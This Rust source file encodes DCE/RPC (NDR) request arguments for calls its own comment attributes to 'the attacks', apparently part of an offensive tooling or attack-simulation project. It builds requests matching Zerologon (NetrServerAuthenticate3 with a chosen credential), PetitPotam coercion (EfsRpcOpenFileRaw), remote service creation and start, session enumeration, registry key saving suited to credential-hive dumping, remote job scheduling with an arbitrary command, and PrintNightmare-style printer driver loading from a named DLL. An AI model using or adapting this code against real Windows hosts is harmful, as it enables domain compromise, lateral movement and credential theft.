//! Arguments of remote procedure calls in NDR, the encoding of DCE/RPC, for the calls that
//! the attacks make.

#[derive(Default)]
pub struct Ndr {
    b: Vec<u8>,
    refs: u32,
}

impl Ndr {
    fn align(&mut self, n: usize) -> &mut Self {
        while !self.b.len().is_multiple_of(n) {
            self.b.push(0);
        }
        self
    }
    pub fn u8(&mut self, v: u8) -> &mut Self {
        self.b.push(v);
        self
    }
    pub fn u16(&mut self, v: u16) -> &mut Self {
        self.align(2).b.extend(v.to_le_bytes());
        self
    }
    pub fn u32(&mut self, v: u32) -> &mut Self {
        self.align(4).b.extend(v.to_le_bytes());
        self
    }
    pub fn raw(&mut self, v: &[u8]) -> &mut Self {
        self.b.extend(v);
        self
    }
    /// A non-null unique pointer; what it points to follows.
    pub fn ptr(&mut self) -> &mut Self {
        self.refs += 1;
        let r = 0x0002_0000 + self.refs * 4;
        self.u32(r)
    }
    pub fn null(&mut self) -> &mut Self {
        self.u32(0)
    }
    /// A conformant varying string of UTF-16 characters, ending in a zero.
    pub fn wstr(&mut self, s: &str) -> &mut Self {
        let w: Vec<u16> = s.encode_utf16().chain([0]).collect();
        self.u32(w.len() as u32).u32(0).u32(w.len() as u32);
        for c in w {
            self.b.extend(c.to_le_bytes());
        }
        self
    }
    pub fn opt_wstr(&mut self, s: &str) -> &mut Self {
        self.ptr().wstr(s)
    }
    /// A context handle, which the server returned earlier.
    pub fn handle(&mut self, seed: u8) -> &mut Self {
        self.u32(0).raw(&[seed; 16])
    }
    /// RRP_UNICODE_STRING: lengths in bytes, then a pointer to the characters.
    pub fn counted(&mut self, s: &str) -> &mut Self {
        let n = (s.encode_utf16().count() as u16 + 1) * 2;
        self.u16(n).u16(n).ptr();
        self.wstr(s)
    }
    pub fn done(&mut self) -> Vec<u8> {
        self.align(4);
        std::mem::take(&mut self.b)
    }
}

pub fn req_challenge(dc: &str, computer: &str) -> Vec<u8> {
    Ndr::default().opt_wstr(&format!(r"\\{dc}")).wstr(computer).raw(&[0; 8]).done()
}

/// NetrServerAuthenticate3, with the given credential.
pub fn authenticate3(dc: &str, credential: [u8; 8]) -> Vec<u8> {
    let mut n = Ndr::default();
    n.opt_wstr(&format!(r"\\{dc}")).wstr(&format!("{dc}$")).u16(6).wstr(dc);
    n.raw(&credential).u32(0x212f_ffff).done()
}

pub fn efs_open_file_raw(path: &str) -> Vec<u8> {
    Ndr::default().wstr(path).u32(0).done()
}

pub fn open_sc_manager(host: &str) -> Vec<u8> {
    Ndr::default().opt_wstr(&format!(r"\\{host}")).opt_wstr("ServicesActive").u32(0xf003f).done()
}

pub fn create_service(name: &str, binary: &str) -> Vec<u8> {
    let mut n = Ndr::default();
    n.handle(1).wstr(name).opt_wstr(name).u32(0xf01ff).u32(0x10).u32(3).u32(0).wstr(binary);
    n.null().null().null().u32(0).null().null().u32(0).done()
}

pub fn start_service() -> Vec<u8> {
    Ndr::default().handle(2).u32(0).null().done()
}

pub fn session_enum(host: &str) -> Vec<u8> {
    let mut n = Ndr::default();
    n.opt_wstr(&format!(r"\\{host}")).null().null();
    n.u32(10).u32(10).ptr().u32(0).null();
    n.u32(u32::MAX).ptr().u32(0).done()
}

pub fn open_local_machine() -> Vec<u8> {
    Ndr::default().null().u32(0x0200_0000).done()
}

pub fn reg_open_key(key: &str) -> Vec<u8> {
    Ndr::default().handle(3).counted(key).u32(0).u32(0x0200_0000).done()
}

pub fn reg_save_key(file: &str) -> Vec<u8> {
    Ndr::default().handle(4).counted(file).null().done()
}

pub fn job_add(host: &str, command: &str) -> Vec<u8> {
    let mut n = Ndr::default();
    n.opt_wstr(&format!(r"\\{host}"));
    n.u32(36_000_000).u32(0).u8(0).u8(0x10).ptr();
    n.wstr(command).done()
}

pub fn add_printer_driver(host: &str, dll: &str) -> Vec<u8> {
    let mut n = Ndr::default();
    n.opt_wstr(&format!(r"\\{host}"));
    n.u32(2).u32(2).ptr();
    n.u32(3).ptr().ptr().ptr().ptr().ptr();
    n.wstr("1234").wstr("Windows x64").wstr(dll).wstr(dll).wstr(dll);
    n.u32(0x8014).done()
}
